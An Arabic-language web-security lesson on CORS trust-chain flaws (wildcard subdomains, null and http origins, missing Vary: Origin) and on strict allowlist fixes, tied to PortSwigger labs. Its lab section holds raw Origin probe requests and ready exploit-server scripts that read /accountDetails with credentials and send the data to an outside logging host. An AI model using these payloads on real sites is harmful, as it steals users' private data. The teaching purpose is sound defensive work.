---
id: LSN-046
title: CORS Trust Chains (Subdomains, Null Origin, Credentials, and Defense)
level: 2
module: MOD-04
prereqs: [LSN-025, LSN-047]
concepts: [cors-chains, subdomain-trust, pre-flight, same-site, internal-origins]
labs: [LAB-008]
assessment: ASM-003
sources: [SRC-0019, SRC-0020, SRC-0025, SRC-0035]
status: complete
verified: 2026-12-30
---

# `LSN-046`: سلاسل أخطاء `CORS` (`CORS Trust Chains`)

بعد هذا الدرس ستستطيع تحليل **كيف تنكسر حدود الثقة** حتى عندما لا يعكس الخادم *كل* `Origin`، مثل الوثوق الأعمى بكل النطاقات الفرعية (`*.example.invalid`) أو دمج خلل `XSS` في نطاق ثانوي منخفض الحساسية أو `Subdomain Takeover` مع سياسة `CORS` متساهلة على الـ `API` الرئيسية، وبناء سياسة ثقة صارمة.

## الهدف التعليمي

في `LSN-025` درسنا الأخطاء المباشرة (عكس أي `Origin` مع `ACAC: true`). لكن في الشركات الواقعية، تكون الثغرات أكثر دقة: غالبًا ما يضع الفريق قاعدة تبدو "معقولة" مثل السماح لجميع نطاقات الشركة الفرعية (`*.corp.invalid`)، ثم يُنسى أن نطاقًا فرعيًا قديمًا أو مدونة خارجية مصابة بـ `XSS` تحوّلت إلى جسر لقراءة بيانات التطبيق الأساسي!

## المتطلبات

- إتمام [LSN-025](../../L1_core-web-vulns/L1-13_cors/lesson.md).
- (تُستكمَل صلة `Subdomain Takeover` في الدرس التالي مباشرةً [LSN-047](../L2-19_subdomain-takeover/lesson.md)).

## الشرح النظري

### 1. كيف تنشأ سلسلة `CORS`؟

```mermaid
flowchart LR
    S["نطاق فرعي منخفض الثقة (promo.corp.invalid)"] -->|"يصاب بـ XSS أو Takeover"| B["متصفح الضحية يرسل طلبًا نحو api.corp.invalid"]
    B -->|"CORS تثق بـ *.corp.invalid + ACAC: true + Same-Site!"| API["api.corp.invalid تعيد بيانات خاصة"]
    API --> S
```

### 2. مقارنة نماذج سلاسل الثقة الخطرة في `CORS` (`SRC-0035`)

| النمط | لماذا يظنه المطور آمنًا؟ | أين ينكسر الافتراض؟ | الحل المعماري الصحيح |
|---|---|---|---|
| **1. الثقة بجميع `*.corp.invalid`** | "كلها نطاقاتنا" | نطاق تسويقي/قديم مصاب بـ `XSS` أو `Subdomain Takeover`، ولاحظ أنها أيضًا **`Same-Site`**! | قائمة بيضاء صريحة (`Exact Origins`) للأصول الحساسة فقط |
| **2. الثقة بأصل `http://` غير مشفر** | "لأغراض التوافق القديم" | اعتراض الشبكة (`MITM`) قد يتيح حقن سكربت في سياق `http://` ثم قراءة `https://api` | حصر `ALLOWED_ORIGINS` بـ **`https://`** فقط |
| **3. الثقة بـ `Origin: null`** | "تسهيل اختبار ملفات محلية" | إطارات `sandbox` وسياقات أخرى قد تولّد `null` | منع `null` تمامًا في الإنتاج |
| **4. إغفال `Vary: Origin` مع `CDN`** | "الـ `API` ديناميكية" | قد يخزن وسيط نسخة تحمل `ACAO` لنطاق فرعي معين ويعيدها لغيره | إضافة **`Vary: Origin`** و`Cache-Control: no-store` للبيانات الخاصة |
| **5. `Access-Control-Allow-Credentials` مع `Methods`/`Headers` واسعة** | "مرونة للواجهة" | يتيح للمتصفح إرسال أفعال حساسة ورؤوس مخصصة من الأصل المصاب | تقييد `Allow-Methods` و`Allow-Headers` لأقل حاجة ممكنة |

### 3. أهمية التمييز بين `Same-Site` و`Cross-Origin` داخل السلاسل

كما تعلمنا في `LSN-004`، إذا وثقت `api.corp.invalid` بنطاق فرعي مثل `promo.corp.invalid` مع `ACAC: true`، فإن **`SameSite=Lax` لن تحمي الضحية أبدًا!** لأن `promo.corp.invalid` و`api.corp.invalid` هما **`Cross-Origin`** لكنهما **`Same-Site`** (نفس `eTLD+1`)، فيُرسل المتصفح كوكي الجلسة تلقائيًا.

### 3.1 خطوات تقييم سلسلة `CORS` بموضوعية قبل التبليغ

1. حدّد هل تعكس الاستجابة أو تقبل أصلًا فرعيًا أو `http://` أو `null` مع `ACAC: true`.
2. تأكّد من احتواء الاستجابة على **بيانات خاصة فعلية** لا بيانات عامة غير حساسة.
3. تحقق من **قابلية إرسال الكوكي أو الاعتماد** في السياق المعني (`Same-Site` للنطاقات الفرعية، أو `SameSite=None` للأصول الخارجية).
4. لا تصنّف ثقة `api.corp.invalid` بنطاق فرعي سليم وحدها كـ `Critical`؛ وثّق بدقة هل يوجد خلل فعلي في ذلك النطاق أم أنها توصية تشديد معمارية (`Defense in Depth`) فقط.

## كيف تعمل الميزة طبيعيًا؟

في بنية سليمة، لا تقبل `api.corp.invalid` إلا قائمة محددة بالاسم (`{"https://app.corp.invalid"}`) ببروتوكول `https://` فقط، ولا تُشرك أبدًا نطاقات التسويق أو الدعم أو الأصول المدارة من طرف ثالث في نفس قائمة `CORS` أو في نفس `Domain=.corp.invalid`، مع توثيق سبب إضافة كل أصل جديد في مراجعة الكود (`PR`).

## موضع الخلل وسببه

1. افتراض أن **جميع النطاقات الفرعية متكافئة الثقة** (`Trust Boundary Collapse`).
2. نسيان حصر `ALLOWED_ORIGINS` بـ `https://` فقط.
3. دمج تطبيقات مختلفة الحساسية تحت نطاق مسجّل واحد (`eTLD+1`) مما يُفقد ميزة `SameSite`.

## سيناريو واقعي (مفاهيمي)

سمحت واجهة `api.bank.invalid` بالوصول مع `ACAC: true` لكل نطاق فرعي من `*.bank.invalid`. في الوقت نفسه، استضافت الشركة مدونة دعائية من طرف ثالث على `news.bank.invalid`. أي ثغرة `XSS` أو إهمال في إدارة `news.bank.invalid` تتحول فورًا إلى قراءة كاملة لبيانات مستخدمي `api.bank.invalid` لأن كوكيز `SameSite=Lax` ستُرسل أيضًا! الإصلاح: قصر `CORS` على `https://app.bank.invalid` وحدها وعزل المدونة في نطاق مستقل تمامًا (`bank-news.invalid`).

## طرق الاكتشاف (المصرح بها وغير المُدمّرة)

- في مراجعة الإعدادات أو عبر `Repeater` بحسابك التجريبي فقط: جرّب إرسال `Origin: https://sub.example.invalid` و`Origin: http://app.example.invalid` و`Origin: null` (مع التحقق من وجود `ACAC: true` وحساسية الاستجابة و`SameSite`).
- عند رصد قاعدة تقبل `*.example.invalid`، اسأل: هل يوجد نطاق فرعي منخفض الثقة أو مهمل داخل `Scope` يرفع الأثر؟ (إن لم يوجد خلل فعلي في نطاق فرعي، تُقيّم الملاحظة بتحفظ لا كـ `Critical`!).

## خطوات التطبيق العملية وطلبات `CORS` الخام (`LAB-008` — `PortSwigger`)

1. **مصفوفة مجسّات `Origin` الأربع داخل `Burp Repeater` (على حسابك التجريبي فقط):**

```http
# 1) عكس أعمى أو خطأ Regex/Prefix:
GET /accountDetails HTTP/1.1
Host: LAB_HOST.web-security-academy.net
Cookie: session=LAB_SESSION
Origin: https://target.com.evil.invalid

# 2) مطابقة نطاق لاحق خاطئة (evil-target):
Origin: https://evil-LAB_HOST.web-security-academy.net

# 3) قبول Origin: null (تُنتَج عبر iframe sandbox!):
Origin: null

# 4) قبول أصل فرعي غير مشفر http:// (في سلسلة MITM/XSS):
Origin: http://stock.LAB_HOST.web-security-academy.net
```

*(لا تعتبر النتيجة ثغرة إلا إذا عادت الاستجابة برأسَي `Access-Control-Allow-Origin: <your-origin>` **مع** `Access-Control-Allow-Credentials: true` واحتوت بيانات خاصة!)*

2. **كود `Exploit Server` الجاهز لإثبات قراءة بيانات الضحية التجريبي:**

```html
<!-- الحالة 1: عكس Origin مباشر -->
<script>
  fetch("https://LAB_HOST.web-security-academy.net/accountDetails", {
    credentials: "include"
  })
    .then(r => r.text())
    .then(d => fetch("https://EXPLOIT_SERVER.exploit-server.net/log?data=" + encodeURIComponent(d)));
</script>

<!-- الحالة 2: قبول Origin: null داخل sandboxed iframe -->
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
  <script>
    fetch('https://LAB_HOST.web-security-academy.net/accountDetails', {credentials:'include'})
      .then(r=>r.text()).then(d=>location='https://EXPLOIT_SERVER.exploit-server.net/log?d='+encodeURIComponent(d));
  </script>
"></iframe>
```

3. **سلسلة `Vary: Origin` + `Web Cache Poisoning`:** إذا عادت `ACAO` متطابقة مع `Origin` المرسل **دون وجود `Vary: Origin`** في استجابة مخزَّنة في `CDN` (`X-Cache: hit`)، يمكن تسميم الـ `Cache` بقيمة `ACAO: https://evil.invalid` لبعض الوقت؛ ادمجها مع `LSN-034`!
4. **تقارير `HackerOne` حقيقية لدراسة الأثر:** [UPchieve #1309435](https://hackerone.com/reports/1309435) (`CORS Misconfiguration` → كشف بيانات حساسة مع `credentials`) · [Argo CD #2326194](https://hackerone.com/reports/2326194) (عيب `CORS` في نظام حقيقي). لاحظ أن **`Origin: *` مع `ACAC: true`** **غير صالح تقنيًا** وترفضه المتصفحات تلقائيًا؛ بل العكس: العكس الديناميكي لرأس `Origin` هو الذي يعمل فعليًا!
5. **قائمة الصيّاد السريعة (`60-Second Checklist`) لتسريع فرز `CORS`:**
   - **الشرط الأول:** اختبر `Origin` على نقاط تحمل **بيانات خاصة للمستخدم** (`/api/me`, `/billing`, `/api-keys`, `/settings`) — لا على `/public/config`!
   - **الشرط الثاني (`SameSite`):** افحص كوكي الجلسة في الاستجابة (`Set-Cookie`)! إذا كانت `SameSite=Lax` أو `Strict` (الافتراضي في المتصفحات الحديثة)، فإن **الأصل الخارجي** (`evil.invalid`) لن يُرسل الكوكي عبر `fetch` — بل تنجح السلسلة **فقط** مع `SameSite=None` أو عبر **`Subdomain` (`Same-Site`)** مصاب بـ `XSS`/`Takeover`!
   - **تذكّر `Bearer Token` في `Authorization` header:** لا يُرسل المتصفح ترويسة `Authorization` تلقائيًا في طلب `Cross-Origin`، لذا `CORS` على `API` تعتمد `Bearer` فقط (بلا كوكي) غالبًا **`Informative`** ما لم يُربط بتسريب الرمز أو قبول `Cookie` احتياطيًا!

## المختبر ورابطه وطريقة تشغيله

## المختبر ورابطه وطريقة تشغيله

- **المختبر المرتبط:** `LAB-008` (`PortSwigger Academy — CORS`, `SRC-0063`). مجاني عن بُعد ولا يحتاج `Docker`.

## التمارين

نفّذ التمارين المتدرجة الأربعة في [exercises.md](exercises.md). الحلول المعزولة في [SOL-L2-18.md](../../../04_solutions/SOL-L2-18.md).

## معايير الأداء

يتحقق الأداء الجيد عندما توضح دور `Same-Site` في سلاسل النطاقات الفرعية، وترفض الوثوق بـ `http://` و`null` و`*.domain`، وتقيم الخطورة بتوازن وصدق.

## الأخطاء الشائعة والتشابهات

| الخطأ الشائع | التصحيح الدقيق |
|---|---|
| التبليغ عن ثقة `api.corp` في `app.corp` وحدها كـ `High` | هذه علاقة مشروعة ومقصودة عادةً ما لم يوجد خلل فعلي في `app.corp` |
| نسيان أن `*.corp.invalid` تقع ضمن نفس `Site` (`Same-Site`) | لا تمنع `SameSite=Lax` تبادل الكوكيز بين النطاقات الفرعية! |
| تجاهل التحقق من `https://` عند فحص `Origin` | قبول `http://` يفتح مخاطر اعتراض الشبكة (`MITM`) |

## مصادر مرجعية محققة

- `SRC-0019`: [MDN — CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS).
- `SRC-0020`: [MDN — Access-Control-Allow-Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Allow-Origin).
- `SRC-0025`: [OWASP ASVS 5.0.0](https://asvs.owasp.org/).
- `SRC-0035`: [OWASP CORS Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/CORS_Security_Cheat_Sheet.html).

## شرط الإتقان القابل للقياس

تُعد متقنًا لهذا الدرس (`Hunting-First`) إذا استطعت: (1) حلّ مختبري **`CORS vulnerability with trusted null origin`** و**`CORS vulnerability with trusted insecure protocols`** (أو `basic origin reflection`) في [LAB-008](../../../02_labs/remote/LAB-008/brief.md) (`Solved`) وحفظ طلب `HTTP` الخام وكود الـ `PoC`، (2) فحص `Vary: Origin` و`Same-Site` قبل التبليغ، (3) كتابة تقرير موجز يتجنب مصيدة `ACAO: *` أو البيانات العامة *(سياسة عزل الأصول إضافة اختيارية +1)*، و(4) تحقيق `>= 4/5` في [self-check.md](self-check.md).
